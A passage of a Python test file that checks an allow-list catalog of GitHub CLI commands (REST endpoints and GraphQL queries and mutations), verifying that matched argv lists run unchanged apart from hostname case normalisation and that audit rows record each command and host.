    "POST repos/{owner}/{repo}/actions/runs/{id}/rerun-failed-jobs": (
        "repos/o/r/actions/runs/99/rerun-failed-jobs"
    ),
    "POST repos/{owner}/{repo}/pulls": "repos/o/r/pulls",
    "POST repos/{owner}/{repo}/pulls/{number}/requested_reviewers": (
        "repos/o/r/pulls/7/requested_reviewers"
    ),
}
_REPOSITORY = ["-F", "owner=o", "-F", "name=r"]
_GRAPHQL = {
    "GRAPHQL query repository.issues blockedBy timelineItems": [
        "-f",
        "query=" + catalog._DEPENDENCY_GRAPH_QUERY,
        *_REPOSITORY,
    ],
    "GRAPHQL query repository.pullRequests summaries": [
        "-f",
        "query=" + _pulls_by_state(catalog._PR_SUMMARY_SELECTION),
        *_REPOSITORY,
    ],
    "GRAPHQL query repository.pullRequests mergeStateStatus": [
        "-f",
        "query=" + _pulls_by_state(catalog._PR_READINESS_SELECTION),
        *_REPOSITORY,
    ],
    "GRAPHQL query viewer search own open pull requests": [
        "-f",
        "query=" + catalog._VIEWER_PULLS_QUERY,
        "-f",
        "q=is:pr is:open archived:false author:@me sort:updated-desc repo:o/r",
        "-F",
        "n=100",
    ],
    "GRAPHQL mutation enablePullRequestAutoMerge": [
        "-f",
        "query=" + catalog._ENABLE_AUTO_MERGE,
        "-F",
        "pr=PR_kwDOAbc",
        "-F",
        "method=SQUASH",
    ],
    "GRAPHQL mutation disablePullRequestAutoMerge": [
        "-f",
        "query=" + catalog._DISABLE_AUTO_MERGE,
        "-F",
        "pr=PR_kwDOAbc",
    ],
    "GRAPHQL mutation markPullRequestReadyForReview": [
        "-f",
        "query=" + catalog._MARK_READY,
        "-F",
        "pr=PR_kwDOAbc",
    ],
}


def _sample(command_id: str) -> list[str]:
    """One argv for *command_id*, spelling its host in mixed case where it takes one."""
    command = catalog.COMMANDS[command_id]
    if command_id.startswith("search prs"):
        return [
            "search",
            "prs",
            "--review-requested=@me",
            "--state=open",
            "--sort=updated",
            "--json",
            catalog._REVIEW_QUEUE_FIELDS,
            "--limit",
            "101",
        ]
    if command_id in _GRAPHQL:
        args = [*command.words, *_GRAPHQL[command_id]]
    else:
        args = [*command.words]
        method = command.flags.get("--method")
        if command.method:
            args += ["--method", command.method]
        elif isinstance(method, frozenset) and command_id.endswith("{name}"):
            args += ["--method", "GET"]
        args.append(_ENDPOINTS[command_id])
        if command.reads_stdin:
            args += ["--input", "-"]
        if "--paginate" in command.flags:
            args.append("--paginate")
        if "--hostname" in command.flags:
            args += ["--hostname", "GHE.Example.Test"]
    jq = command.flags.get("--jq")
    if isinstance(jq, frozenset):
        args += ["--jq", sorted(jq)[0]]
    elif jq is not None:
        args += ["--jq", catalog._REPO_COMMENT_JQ + "}"]
    return args


def test_every_shape_has_a_sample() -> None:
    assert set(_ENDPOINTS) | set(_GRAPHQL) | {"search prs --review-requested=@me"} == set(
        catalog.COMMAND_IDS
    )


@pytest.mark.parametrize(
    "command_id", [c for c in catalog.COMMAND_IDS if c not in OWNED_PULL_COMMANDS]
)
def test_gh_runs_the_argv_the_check_accepted(granted, rows, spawned, command_id) -> None:
    # The pull request writes run only after their ownership check, which
    # test_app_github_cli_ownership.py drives end to end.
    command = catalog.COMMANDS[command_id]
    args = _sample(command_id)
    matched = catalog.match(args, [command_id])
    assert matched is not None and matched.command.id == command_id, args
    granted["declared"] = [command_id]
    result = _sdk().run(args, input_text="{}" if command.reads_stdin else None)
    assert result.ok and result.command == command_id
    [call] = spawned
    assert call["argv"][1:] == list(matched.args)
    assert catalog.match(list(matched.args), [command_id]).args == matched.args
    host = matched.hostname
    assert {r["resources"] for r in rows} == {f"{command_id} host={host or 'github.com'}"}


def test_only_the_host_is_respelled_in_the_argv_gh_runs() -> None:
    args = _sample("GET repos/{owner}/{repo}/pulls/{number}")
    pull = catalog.match(args, catalog.COMMAND_IDS)
    assert pull is not None and "ghe.example.test" in pull.args
    assert "GHE.Example.Test" not in pull.args
    assert [a for a in pull.args if a != "ghe.example.test"] == [
        a for a in args if a != "GHE.Example.Test"
    ]
    label = _sample("DELETE repos/{owner}/{repo}/issues/{number}/labels/{name}")
    assert catalog.match(label, catalog.COMMAND_IDS).args == tuple(label)
